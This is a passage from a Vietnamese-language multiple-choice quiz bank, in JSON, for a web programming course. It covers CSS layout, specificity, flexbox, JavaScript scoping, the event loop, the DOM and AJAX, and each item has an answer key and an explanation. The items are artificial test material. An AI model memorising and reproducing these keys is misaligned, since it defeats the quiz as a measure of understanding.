    "Không cần thẻ `<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">` vì Media Queries tự phát hiện mọi thiết bị.",
    "Viết `@media (min-width: 1024px)` trước rồi mới tới `@media (min-width: 768px)`.",
    "Chỉ dùng `@media (max-width: 320px)` cho mọi thiết bị.",
    "Viết CSS mặc định cho màn hình nhỏ trước, sau đó tăng dần bằng `@media (min-width: 768px)` rồi `@media (min-width: 1024px)`."
   ],
   "key": [
    3
   ],
   "source": "Note.txt & Chapter 2 - Introduction to CSS - 2.pdf",
   "why": "Mobile-first viết style cơ bản cho di động trước, rồi mở rộng dần bằng `min-width` tăng dần (vì trong CSS, quy tắc đứng sau sẽ ghi đè quy tắc đứng trước khi cả hai điều kiện đều đúng). Đồng thời luôn cần thẻ `<meta name=\"viewport\">`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Trong CSS Framework Bootstrap, lớp `.container-fluid` có chức năng gì?",
   "options": [
    "Tạo một vùng chứa (container) có chiều rộng toàn phần (`width: 100%`) trải dài hết toàn bộ chiều rộng của viewport ở mọi breakpoint.",
    "Biến mọi thẻ bên trong thành bố cục bảng (`display: table`).",
    "Tự động ẩn toàn bộ nội dung bên trong khi mở trên màn hình máy tính để bàn.",
    "Tạo một container có chiều rộng cố định bằng pixel và không thay đổi trên thiết bị di động."
   ],
   "key": [
    0
   ],
   "source": "WebPretype_251F_VNese__official.pdf",
   "why": "Trong Bootstrap, `.container` có `max-width` cố định theo từng breakpoint, còn `.container-fluid` luôn chiếm 100% chiều rộng của viewport.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Bài tập nâng cao · CSS Specificity Calculation",
   "q": "Cho đoạn HTML: `<div id=\"app\" class=\"main\"><p class=\"note highlight\" id=\"msg\">Hello</p></div>` và các quy tắc CSS sau:\n```css\n#app p.note { color: red; }\n.main #msg { color: blue; }\ndiv#app .highlight { color: green; }\np#msg.note { color: purple; }\n```\nMàu chữ cuối cùng của thẻ `<p>` là gì và vì sao?",
   "options": [
    "`red`, vì `#app p.note` khai báo đầu tiên và có ID của phần tử cha.",
    "`green`, vì `div#app .highlight` khớp 3 thành phần gồm thẻ, ID và class.",
    "`purple`, vì `p#msg.note` có độ ưu tiên `(0, 1, 1, 1)` bằng `div#app .highlight` và `#app p.note`, nhưng đứng sau cùng trong thứ tự nguồn (cascade).",
    "`blue`, vì `.main #msg` dùng ID trực tiếp của thẻ `<p>` nên có trọng số cao hơn ID của thẻ cha."
   ],
   "key": [
    2
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 2",
   "why": "Tính specificity theo bộ `(inline, ID, class/attr/pseudo-class, element)`: `#app p.note` = `(0,1,1,1)`; `.main #msg` = `(0,1,1,0)`; `div#app .highlight` = `(0,1,1,1)`; `p#msg.note` = `(0,1,1,1)`. Không phân biệt ID cha hay con; ba selector cao nhất hòa `(0,1,1,1)` nên quy tắc khai báo sau cùng (`purple`) thắng.",
   "level": "advanced",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Bài tập nâng cao · Box Model Exact Width",
   "q": "Hai thẻ `<div>` có cùng CSS: `width: 200px; padding: 15px 20px; border: 5px solid #000; margin: 10px;`. Thẻ A dùng `box-sizing: content-box` (mặc định), thẻ B dùng `box-sizing: border-box`. Chiều rộng hiển thị của border-box (tính từ mép ngoài border trái sang phải, không tính margin) của A và B lần lượt là bao nhiêu?",
   "options": [
    "Thẻ A: `200px`, Thẻ B: `200px`.",
    "Thẻ A: `250px`, Thẻ B: `200px`.",
    "Thẻ A: `240px`, Thẻ B: `150px`.",
    "Thẻ A: `270px`, Thẻ B: `220px`."
   ],
   "key": [
    1
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 2",
   "why": "Với `content-box`, tổng chiều rộng border-box = `width` + `padding-left` + `padding-right` + `border-left` + `border-right` = `200 + 20 + 20 + 5 + 5 = 250px` (lưu ý `padding: 15px 20px` nghĩa là trên/dưới 15px, trái/phải 20px). Với `border-box`, `width: 200px` đã bao gồm padding và border nên chiều rộng hiển thị đúng bằng `200px` (phần content bị co còn `150px`).",
   "level": "advanced",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bài tập nâng cao · Flexbox Sizing Calculation",
   "q": "Một flex container có `display: flex; width: 600px;` (không gap, không padding) chứa 2 flex item:\n- Item 1: `flex: 1 0 100px;`\n- Item 2: `flex: 3 0 100px;`\nChiều rộng thực tế sau khi render của Item 1 và Item 2 lần lượt là bao nhiêu?",
   "options": [
    "Item 1: `150px`, Item 2: `450px`.",
    "Item 1: `200px`, Item 2: `400px`.",
    "Item 1: `100px`, Item 2: `500px`.",
    "Item 1: `250px`, Item 2: `350px`."
   ],
   "key": [
    1
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 2",
   "why": "`flex: <grow> <shrink> <basis>`. Tổng `flex-basis` ban đầu là `100 + 100 = 200px`. Không gian dư (free space) là `600 - 200 = 400px`. Không gian dư được chia theo tỉ lệ `flex-grow` 1:3 (tổng 4 phần): Item 1 nhận `100 + 400*(1/4) = 200px`, Item 2 nhận `100 + 400*(3/4) = 400px`. (Nhiều người nhầm là chia toàn bộ 600px theo tỉ lệ 1:3 — điều đó chỉ đúng khi `flex-basis: 0`).",
   "level": "advanced",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.4 Bài tập nâng cao · z-index & Stacking Context Traps",
   "q": "Một modal `.modal` đặt bên trong `.sidebar` có `z-index: 9999`, nhưng vẫn bị che bởi `.header` (anh em với `.sidebar`) dù `.header` chỉ có `z-index: 10`. Khai báo nào trên `.sidebar` **không** tự tạo ra Stacking Context mới?",
   "options": [
    "`.sidebar` có `position: relative; z-index: 1;`.",
    "`.sidebar` có `opacity: 0.99;` (giá trị nhỏ hơn 1).",
    "`.sidebar` có `transform: translateX(0);`.",
    "`.sidebar` có `display: block; overflow: hidden;` (không đặt `z-index` hay `isolation`)."
   ],
   "key": [
    3
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 2",
   "why": "Một Stacking Context mới được tạo bởi: `position` khác `static` kèm `z-index` khác `auto`; `opacity < 1`; `transform` khác `none` (hoặc `filter`, `isolation: isolate`, `position: fixed`). Khi `.sidebar` tạo stacking context với thứ tự thấp hơn `.header`, mọi phần tử con bên trong (dù `z-index: 9999`) đều bị giam trong context của `.sidebar`. `overflow: hidden` đơn thuần không tạo stacking context.",
   "level": "advanced",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Đoạn mã JavaScript sau sẽ in ra màn hình console kết quả nào?\n```javascript\nlet a = [1, 2, 3];\na[10] = 99;\nconsole.log(a.length);\n```",
   "options": [
    "`10`",
    "`4`",
    "`3`",
    "`11`"
   ],
   "key": [
    3
   ],
   "source": "WebPretype_251F_VNese__official.pdf & Chapter 3 - Introduction to Javascript.pdf",
   "why": "Mảng trong JavaScript là mảng thưa (sparse array): khi gán phần tử ở chỉ số 10 (`a[10] = 99`), các vị trí từ 3 đến 9 trở thành khe trống (empty slots) và thuộc tính `length` tự động cập nhật thành `max_index + 1 = 11`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Đoạn mã JavaScript sau in ra kết quả gì?\n```javascript\nlet a = { x: 1 };\nlet b = { x: 1 };\nconsole.log(a == b);\n```",
   "options": [
    "`false`",
    "Lỗi `TypeError`",
    "`true`",
    "`undefined`"
   ],
   "key": [
    0
   ],
   "source": "WebPretype_251F_VNese__official.pdf",
   "why": "Trong JavaScript, Object được so sánh theo **tham chiếu vùng nhớ** (reference), không so sánh theo giá trị thuộc tính. Vì `a` và `b` là hai đối tượng khác nhau trong bộ nhớ nên `a == b` và `a === b` đều trả về `false`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Xét kết quả ép kiểu ngầm (type coercion) trong JavaScript. Giá trị của biểu thức `\"5\" + 3` và `\"5\" - 3` lần lượt là gì?",
   "options": [
    "`8` (số) và `2` (số)",
    "`\"53\"` (chuỗi) và `NaN`",
    "`\"53\"` (chuỗi) và `2` (số)",
    "`\"8\"` (chuỗi) và `\"2\"` (chuỗi)"
   ],
   "key": [
    2
   ],
   "source": "Note.txt & Chapter 3 - Introduction to Javascript.pdf",
   "why": "Toán tử `+` ưu tiên nối chuỗi khi có một toán hạng là chuỗi (`\"5\" + 3 === \"53\"`). Ngược lại, toán tử `-` chỉ có nghĩa số học nên JS ép `\"5\"` sang số `5`, cho ra `5 - 3 === 2`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Cú pháp nào là ĐÚNG để nhúng một tệp JavaScript bên ngoài (`app.js`) vào trang HTML5?",
   "options": [
    "`<link rel=\"script\" href=\"app.js\">`",
    "`<script src=\"app.js\"></script>`",
    "`<script href=\"app.js\"></script>`",
    "`<js src=\"app.js\"></js>`"
   ],
   "key": [
    1
   ],
   "source": "WebPretype_251F_VNese__official.pdf & Chapter 3 - Introduction to Javascript.pdf",
   "why": "Thẻ `<script>` dùng thuộc tính `src` (không phải `href`) để nhúng tệp JS ngoài và bắt buộc có thẻ đóng `</script>`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "So sánh từ khóa khai báo biến `var`, `let` và `const` trong ES6+, phát biểu nào sau đây là **SAI**?",
   "options": [
    "`const` không cho phép gán lại biến, nhưng nếu biến tham chiếu tới một Object hoặc Array thì vẫn có thể thay đổi thuộc tính/phần tử bên trong.",
    "`var` được hoist và khởi tạo giá trị mặc định là `undefined`; `let` và `const` nằm trong Temporal Dead Zone (TDZ) nếu truy cập trước dòng khai báo.",
    "`let` và `const` có phạm vi khối (block scope `{ ... }`), còn `var` có phạm vi hàm (function scope).",
    "`let` cho phép khai báo lại cùng một tên biến nhiều lần trong cùng một block scope mà không báo lỗi."
   ],
   "key": [
    3
   ],
   "source": "Chapter 3 - Introduction to Javascript.pdf & 04. JavaScript.pdf",
   "why": "`let` và `const` có block scope, chịu TDZ và KHÔNG cho phép khai báo lại cùng tên trong cùng phạm vi. `const` chỉ cố định tham chiếu (binding), không đóng băng nội dung Object/Array.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
   "q": "Sự khác biệt giữa toán tử `==` và `===` trong JavaScript là gì?",
   "options": [
    "`===` so sánh sâu (deep equality) nội dung của hai Object, còn `==` chỉ so sánh tham chiếu.",
    "`==` so sánh giá trị sau khi thực hiện ép kiểu ngầm (ví dụ `0 == \"0\"` là `true`), còn `===` so sánh nghiêm ngặt cả kiểu dữ liệu lẫn giá trị (`0 === \"0\"` là `false`).",
    "Không có sự khác biệt nào trong ECMAScript 6 trở lên.",
    "`==` chỉ dùng cho số nguyên, còn `===` chỉ dùng cho chuỗi ký tự."
   ],
   "key": [
    1
   ],
   "source": "Chapter 3 - Introduction to Javascript.pdf",
   "why": "`===` (strict equality) không ép kiểu ngầm, giúp tránh nhiều lỗi tinh vi như `\"\" == 0` (`true`) hay `null == undefined` (`true`).",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.2 Hàm, Closure & Đối tượng",
   "q": "Đoạn mã JavaScript sau sử dụng Closure sẽ in ra kết quả nào?\n```javascript\nfunction makeCounter() {\n  let count = 0;\n  return function() {\n    count++;\n    return count;\n  };\n}\nconst c = makeCounter();\nconsole.log(c(), c());\n```",
   "options": [
    "`0 1`",
    "`1 2`",
    "`1 1`",
    "`undefined undefined`"
   ],
   "key": [
    1
   ],
   "source": "Chapter 3 - Introduction to Javascript.pdf",
   "why": "Hàm ẩn danh trả về tạo thành một Closure \"nhớ\" môi trường từ vựng (lexical environment) chứa biến `count` của `makeCounter()`. Do đó, mỗi lần gọi `c()`, biến `count` tăng liên tục từ 0 → 1 → 2.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.2 Hàm, Closure & Đối tượng",
   "q": "Xét điểm khác biệt giữa **Function Declaration** (`function foo() {}`) và **Arrow Function** (`const foo = () => {}`) trong JavaScript. Phát biểu nào sau đây là **SAI**?",
   "options": [
    "Arrow Function luôn tự động tạo đối tượng `arguments` riêng giống hệt Function Declaration.",
    "Function Declaration được hoist toàn bộ thân hàm nên có thể gọi trước vị trí định nghĩa trong cùng phạm vi.",
    "Arrow Function không có ngữ cảnh `this` riêng mà kế thừa `this` từ phạm vi từ vựng (lexical scope) bao quanh nó.",
    "Arrow Function không thể dùng làm hàm tạo (constructor) với từ khóa `new`."
   ],
   "key": [
    0
   ],
   "source": "Chapter 3 - Introduction to Javascript.pdf & Note.txt",
   "why": "Function Declaration được hoist đầy đủ; Arrow Function kế thừa lexical `this`, không có `arguments` riêng và không thể gọi với `new`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.2 Hàm, Closure & Đối tượng",
   "q": "Cho mảng `const nums = [1, 2, 3, 4];`. Biểu thức `nums.filter(x => x % 2 === 0).map(x => x * 10)` trả về kết quả nào?",
   "options": [
    "`[10, 30]`",
    "`60`",
    "`[false, 20, false, 40]`",
    "`[20, 40]`"
   ],
   "key": [
    3
   ],
   "source": "Chapter 3 - Introduction to Javascript.pdf",
   "why": "`filter` lọc các phần tử chẵn cho ra `[2, 4]`, sau đó `map` nhân mỗi phần tử với 10 cho ra mảng mới `[20, 40]` mà không làm thay đổi mảng `nums` gốc.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.3 Xử lý sự kiện & Bất đồng bộ",
   "q": "Trong mô hình lan truyền sự kiện DOM (Event Propagation), hai phương thức `event.preventDefault()` và `event.stopPropagation()` khác nhau như thế nào?",
   "options": [
    "Cả hai phương thức có tác dụng hoàn toàn giống nhau và có thể thay thế cho nhau.",
    "`preventDefault()` chỉ hoạt động trên sự kiện bàn phím, còn `stopPropagation()` chỉ hoạt động trên sự kiện chuột.",
    "`preventDefault()` ngăn hành vi mặc định của trình duyệt (như chuyển trang khi bấm `<a>` hoặc gửi form khi bấm `submit`), còn `stopPropagation()` ngăn sự kiện tiếp tục nổi bọt (bubbling) hoặc đi xuống các phần tử tổ tiên/con khác.",
    "`stopPropagation()` ngăn gửi form mặc định, còn `preventDefault()` xóa toàn bộ event listener trên trang."
   ],
   "key": [
    2
   ],
   "source": "Chapter 3 - Introduction to Javascript.pdf & 04. JavaScript.pdf",
   "why": "Đây là cặp phương thức cốt lõi khi xử lý Event Object: `preventDefault()` chặn hành động mặc định của trình duyệt, còn `stopPropagation()` chặn sự kiện lan truyền tiếp trong cây DOM.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.3 Xử lý sự kiện & Bất đồng bộ",
   "q": "Tại sao trong bài giảng CO3049, giảng viên thường khuyên đặt thẻ `<script>` ở ngay trước thẻ đóng `</body>` hoặc dùng thuộc tính `defer` / sự kiện `DOMContentLoaded`?",
   "options": [
    "Để trình duyệt bỏ qua việc kiểm tra lỗi cú pháp của JavaScript.",
    "Để đảm bảo các phần tử HTML đã được trình duyệt phân tích thành cây DOM trước khi mã JavaScript truy cập vào chúng, đồng thời tránh chặn việc hiển thị giao diện trang.",
    "Vì mã JavaScript đặt ở cuối trang sẽ tự động chạy trên máy chủ thay vì trình duyệt.",
    "Vì trình duyệt không cho phép đặt thẻ `<script>` bên trong thẻ `<head>`."
   ],
   "key": [
    1
   ],
   "source": "Note.txt & Chapter 3 - Introduction to Javascript.pdf",
   "why": "Trình duyệt phân tích HTML tuần tự từ trên xuống. Nếu `<script>` đồng bộ nằm trong `<head>` và truy cập DOM ngay lập tức, phần tử có thể chưa tồn tại (`null`) và quá trình render trang bị chặn.",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.3 Xử lý sự kiện & Bất đồng bộ",
   "q": "Đoạn mã JavaScript sau (liên quan đến Event Loop và Promise) sẽ in ra thứ tự nào?\n```javascript\nconsole.log('A');\nsetTimeout(() => console.log('B'), 0);\nPromise.resolve().then(() => console.log('C'));\nconsole.log('D');\n```",
   "options": [
    "`A`, `D`, `B`, `C`",
    "`A`, `D`, `C`, `B`",
    "`A`, `C`, `D`, `B`",
    "`A`, `B`, `C`, `D`"
   ],
   "key": [
    1
   ],
   "source": "Chapter 3 - Introduction to Javascript.pdf",
   "why": "Mã đồng bộ chạy trước (`A`, `D`). Sau đó Event Loop ưu tiên hàng đợi Microtask (`Promise.then` → `C`) trước hàng đợi Macrotask/Task (`setTimeout` → `B`).",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.3 Xử lý sự kiện & Bất đồng bộ",
   "q": "Sự khác biệt giữa `setTimeout(fn, 1000)` và `setInterval(fn, 1000)` trong JavaScript là gì?",
   "options": [
    "`setTimeout` tính thời gian bằng giây, còn `setInterval` tính bằng mili-giây.",
    "`setInterval` chỉ chạy tối đa 10 lần rồi tự dừng.",
    "`setTimeout` thực thi hàm `fn` một lần duy nhất sau ít nhất 1000ms; `setInterval` lặp đi lặp lại việc gọi hàm `fn` sau mỗi chu kỳ 1000ms cho đến khi bị dừng bằng `clearInterval()`.",
    "`setTimeout` chạy đồng bộ làm treo trình duyệt 1 giây; `setInterval` chạy bất đồng bộ."
   ],
   "key": [
    2
   ],
   "source": "Chapter 3 - Introduction to Javascript.pdf & CO3049_Laptrinhweb_chitiet.pdf",
   "why": "Cả hai đều là Timer Events bất đồng bộ tính theo mili-giây: `setTimeout` chạy 1 lần (hủy bằng `clearTimeout`), `setInterval` chạy lặp lại (hủy bằng `clearInterval`).",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.1 Bài tập nâng cao · JavaScript Event Loop",
   "q": "Đoạn mã JavaScript sau in ra thứ tự kết quả nào trên console?\n```js\nconsole.log('1');\nsetTimeout(() => console.log('2'), 0);\nPromise.resolve().then(() => {\n  console.log('3');\n  setTimeout(() => console.log('4'), 0);\n}).then(() => console.log('5'));\nconsole.log('6');\n```",
   "options": [
    "`1, 6, 2, 3, 5, 4`",
    "`1, 6, 3, 5, 2, 4`",
    "`1, 3, 5, 6, 2, 4`",
    "`1, 6, 3, 2, 5, 4`"
   ],
   "key": [
    1
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 3",
   "why": "Call Stack chạy đồng bộ in `1` và `6`, đồng thời đưa `setTimeout(2)` vào Macrotask Queue và callback `.then(3)` vào Microtask Queue. Sau khi Call Stack rỗng, Event Loop xả toàn bộ Microtask Queue: in `3` (xếp `setTimeout(4)` vào Macrotask Queue), tiếp tục chạy `.then(5)` in `5`. Khi Microtask Queue rỗng mới lấy từng Macrotask: in `2`, rồi `4`.",
   "level": "advanced",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.2 Bài tập nâng cao · Closure & Loop Variable Scope",
   "q": "So sánh output của hai vòng lặp sau khi các callback `setTimeout` chạy xong:\n```js\nfor (var i = 0; i < 3; i++) {\n  setTimeout(() => console.log('A:', i), 10);\n}\nfor (let j = 0; j < 3; j++) {\n  setTimeout(() => console.log('B:', j), 10);\n}\n```\nKết quả chính xác là gì?",
   "options": [
    "`A: 0, A: 1, A: 2` và `B: 0, B: 1, B: 2`",
    "`A: 3, A: 3, A: 3` và `B: 3, B: 3, B: 3`",
    "`A: 3, A: 3, A: 3` và `B: 0, B: 1, B: 2`",
    "`A: 2, A: 2, A: 2` và `B: 0, B: 1, B: 2`"
   ],
   "key": [
    2
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 3",
   "why": "`var i` có phạm vi function/global nên cả 3 closure đều tham chiếu đến cùng một biến `i`; khi vòng lặp kết thúc, `i` đã tăng lên `3`, nên cả 3 lần đều in `A: 3`. Ngược lại, `let j` tạo một lexical binding mới cho mỗi lần lặp, nên mỗi closure giữ giá trị `j` riêng là `0, 1, 2`.",
   "level": "advanced",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.3 Bài tập nâng cao · `this` Binding & Arrow Functions",
   "q": "Cho đoạn mã JavaScript sau (chạy ở strict mode):\n```js\nconst user = {\n  name: 'Lan',\n  greet() { return this.name; },\n  greetArrow: () => this?.name\n};\nconst fn = user.greet;\nconsole.log(user.greet(), user.greetArrow(), fn.call({ name: 'Minh' }));\n```\nOutput trên console là gì?",
   "options": [
    "`Lan`, `Lan`, `Minh`",
    "`Lan`, `undefined`, `Minh`",
    "`Lan`, `undefined`, `undefined`",
    "`undefined`, `Lan`, `Minh`"
   ],
   "key": [
    1
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 3",
   "why": "`user.greet()` gọi như method của `user` nên `this === user` → `'Lan'`. `greetArrow` là arrow function nên không có `this` riêng mà kế thừa lexical `this` từ phạm vi ngoài (trong strict mode/module là `undefined` hoặc global không có `name`) → `undefined`. `fn.call({ name: 'Minh' })` gán tường minh `this` cho regular function → `'Minh'`.",
   "level": "advanced",
   "lo": "L.O.1.2"
  },
  {
   "section": "3.4 Bài tập nâng cao · Event Propagation & preventDefault",
   "q": "Cho cấu trúc `<div id=\"parent\"><a id=\"link\" href=\"https://example.com\">Đi tới</a></div>`. Gắn listener:\n```js\nparent.addEventListener('click', () => console.log('P-cap'), true);\nparent.addEventListener('click', () => console.log('P-bub'), false);\nlink.addEventListener('click', (e) => {\n  e.stopPropagation();\n  console.log('L');\n});\n```\nKhi người dùng click vào `#link`, phát biểu nào sau đây là **SAI**?",
   "options": [
    "Console in ra `P-cap` rồi đến `L`.",
    "`P-bub` KHÔNG được in ra vì `e.stopPropagation()` ở `#link` đã chặn pha bubbling lên `#parent`.",
    "Trình duyệt VẪN điều hướng sang `https://example.com` vì `e.stopPropagation()` không ngăn hành vi mặc định của thẻ `<a>`.",
    "`P-cap` cũng bị chặn bởi `e.stopPropagation()` nên chỉ in ra `L`."
   ],
   "key": [
    3
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 3",
   "why": "Sự kiện đi qua pha Capturing từ ngoài vào trong trước nên `P-cap` (`useCapture = true`) chạy trước khi tới target `#link`. Tại `#link`, `e.stopPropagation()` chặn lan truyền tiếp lên pha Bubbling nên `P-bub` không chạy. Tuy nhiên muốn chặn chuyển trang của thẻ `<a>` phải gọi `e.preventDefault()`.",
   "level": "advanced",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.1 Cây DOM & Thao tác phần tử",
   "q": "Trong DOM (Document Object Model), tài liệu HTML được biểu diễn theo cấu trúc dữ liệu nào và nút gốc đại diện cho toàn bộ tài liệu là đối tượng nào?",
   "options": [
    "Cấu trúc hàng đợi (Queue) với phần tử gốc là `body`.",
    "Cấu trúc bảng băm (Hash Table) với khóa gốc là `window.location`.",
    "Cấu trúc cây phân cấp (DOM Tree) với đối tượng gốc là `document`.",
    "Cấu trúc đồ thị có chu trình với nút gốc là `head`."
   ],
   "key": [
    2
   ],
   "source": "Chapter 6 - DOM - AJAX - Jquery.pdf",
   "why": "DOM mô hình hóa tài liệu HTML thành cây các Node (Element Node, Text Node, Attribute Node...) bắt đầu từ nút gốc `document`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.1 Cây DOM & Thao tác phần tử",
   "q": "So sánh thuộc tính `element.innerHTML` và `element.textContent` khi gán chuỗi `\"<b>Xin chào</b>\"` vào một thẻ `<div>`, phát biểu nào là ĐÚNG?",
   "options": [
    "`innerHTML` phân tích chuỗi như mã HTML và hiển thị chữ **Xin chào** in đậm; `textContent` chèn nguyên văn chuỗi ký tự `<b>Xin chào</b>` và an toàn hơn trước lỗ hổng XSS.",
    "`textContent` phân tích mã HTML, còn `innerHTML` chỉ chèn văn bản thuần.",
    "`textContent` chỉ hoạt động trên thẻ `<input>`.",
    "Cả hai đều thực thi thẻ `<script>` bên trong chuỗi ngay lập tức."
   ],
   "key": [
    0
   ],
   "source": "Chapter 6 - DOM - AJAX - Jquery.pdf & Web Security.pdf",
   "why": "`innerHTML` parse HTML (nên dễ bị DOM-based XSS nếu gán dữ liệu chưa lọc từ người dùng), trong khi `textContent` chỉ xử lý thuần văn bản nên an toàn trước XSS.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.1 Cây DOM & Thao tác phần tử",
   "q": "Cặp phương thức DOM nào đều trả về **một phần tử duy nhất** (hoặc `null`)?",
   "options": [
    "`getElementById` và `querySelector`",
    "`getElementById` và `querySelectorAll`",
    "`querySelector` và `getElementsByClassName`",
    "`getElementsByTagName` và `getElementsByName`"
   ],
   "key": [
    0
   ],
   "source": "Chapter 6 - DOM - AJAX - Jquery.pdf",
   "why": "`getElementById` và `querySelector` (lấy phần tử đầu tiên khớp CSS selector) trả về 1 Element hoặc `null`. Trong khi đó `getElementsByClassName` trả về `HTMLCollection` sống và `querySelectorAll` trả về `NodeList` tĩnh.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.1 Cây DOM & Thao tác phần tử",
   "q": "Để tạo mới một phần tử `<li>` chứa văn bản `\"Mục mới\"` và gắn nó vào cuối danh sách `<ul id=\"todo\">` bằng Vanilla JavaScript DOM API, trình tự nào sau đây là ĐÚNG?",
   "options": [
    "`const li = new Element('li'); document.body.insert(li);`",
    "`const li = document.newNode('li'); document.getElementById('todo').push(li);`",
    "`const li = document.createElement('li'); li.textContent = 'Mục mới'; document.getElementById('todo').appendChild(li);`",
    "`document.getElementById('todo').createElement('li', 'Mục mới');`"
   ],
   "key": [
    2
   ],
   "source": "Chapter 6 - DOM - AJAX - Jquery.pdf",
   "why": "Chuẩn DOM API sử dụng `document.createElement(tag)` để tạo Element node và `parent.appendChild(child)` (hoặc `parent.append(child)`) để chèn vào cây DOM.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.2 AJAX, XMLHttpRequest & Fetch",
   "q": "Tại sao kỹ thuật AJAX (Asynchronous JavaScript and XML) được gọi là **bất đồng bộ** (asynchronous)?",
   "options": [
    "AJAX chặn toàn bộ mã JavaScript và đóng băng giao diện cho đến khi tải lại toàn bộ trang HTML.",
    "AJAX luôn gửi đồng thời ít nhất 10 yêu cầu tới nhiều máy chủ khác nhau.",
    "Trình duyệt gửi yêu cầu HTTP ngầm tới máy chủ và vẫn tiếp tục cho phép người dùng tương tác với trang web trong khi chờ phản hồi, rồi chỉ cập nhật một phần giao diện khi có kết quả.",
    "AJAX tự động đồng bộ hóa dữ liệu giữa tất cả các tab đang mở của trình duyệt."
   ],
   "key": [
    2
   ],
   "source": "WebPretype_251F_VNese__official.pdf & Chapter 6 - DOM - AJAX - Jquery.pdf",
   "why": "Bản chất bất đồng bộ của AJAX cho phép trao đổi dữ liệu nền với server và cập nhật cục bộ DOM mà không phải reload toàn trang hay làm treo giao diện.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.2 AJAX, XMLHttpRequest & Fetch",
   "q": "Khi sử dụng đối tượng `XMLHttpRequest` trong AJAX, điều kiện nào trong hàm callback `onreadystatechange` xác nhận yêu cầu đã hoàn tất và máy chủ trả về thành công?",
   "options": [
    "`this.readyState === 4 && this.status === 404`",
    "`this.readyState === 4 && this.status === 200`",
    "`this.readyState === 2 && this.status === 200`",
    "`this.readyState === 1 && this.status === 500`"
   ],
   "key": [
    1
   ],
   "source": "Chapter 6 - DOM - AJAX - Jquery.pdf & 06. AJAX.pdf",
   "why": "`readyState` có 5 trạng thái (0: UNSENT, 1: OPENED, 2: HEADERS_RECEIVED, 3: LOADING, 4: DONE). Kết hợp `readyState === 4` và mã HTTP `status === 200` (OK) báo hiệu dữ liệu phản hồi đã sẵn sàng.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.2 AJAX, XMLHttpRequest & Fetch",
   "q": "Khi sử dụng Fetch API hiện đại trong JavaScript:\n```javascript\nfetch('/api/products')\n  .then(res => res.json())\n  .then(data => console.log(data))\n  .catch(err => console.error(err));\n```\nĐiều gì xảy ra nếu máy chủ trả về mã lỗi HTTP `404 Not Found`?",
   "options": [
    "Trình duyệt tự động chuyển hướng sang trang `/404.html`.",
    "`fetch()` KHÔNG tự động reject Promise đối với lỗi HTTP 404/500 mà vẫn đi vào `.then()` với `res.ok === false`; cần tự kiểm tra `if (!res.ok) throw new Error(...)`.",
    "`fetch()` lập tức nhảy thẳng vào nhánh `.catch()` mà không chạy `.then()` đầu tiên.",
    "`fetch()` tự động thử lại yêu cầu 3 lần rồi mới trả về `null`."
   ],
   "key": [
    1
   ],
   "source": "Chapter 6 - DOM - AJAX - Jquery.pdf",
   "why": "Đặc điểm rất hay bị bẫy của Fetch API: Promise chỉ bị reject khi có lỗi mạng (network failure) hoặc bị hủy (abort), còn phản hồi HTTP 4xx/5xx vẫn resolve Promise với `res.ok === false`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "4.2 AJAX, XMLHttpRequest & Fetch",
   "q": "So sánh định dạng trao đổi dữ liệu **JSON** và **XML** trong AJAX/Web Services, phát biểu nào sau đây là **SAI**?",
   "options": [
    "Trong JSON chuẩn, tên khóa (key) của đối tượng phải được đặt trong dấu nháy kép `\"...\"`.",
    "XML không thể truyền qua giao thức HTTP bằng `XMLHttpRequest`.",
    "JSON hỗ trợ trực tiếp kiểu mảng (`[...]`), số, boolean và `null`; XML biểu diễn dữ liệu dạng cây thẻ lồng nhau và hỗ trợ thuộc tính/namespace/XSD mạnh mẽ.",
    "JSON có cú pháp gọn nhẹ hơn XML (không có thẻ đóng mở lặp lại), giảm kích thước băng thông và phân tích rất nhanh trong JavaScript."
   ],
   "key": [
    1
   ],
   "source": "Chapter 8 - Web Services.pdf & WebPretype_251F_VNese__official.pdf",
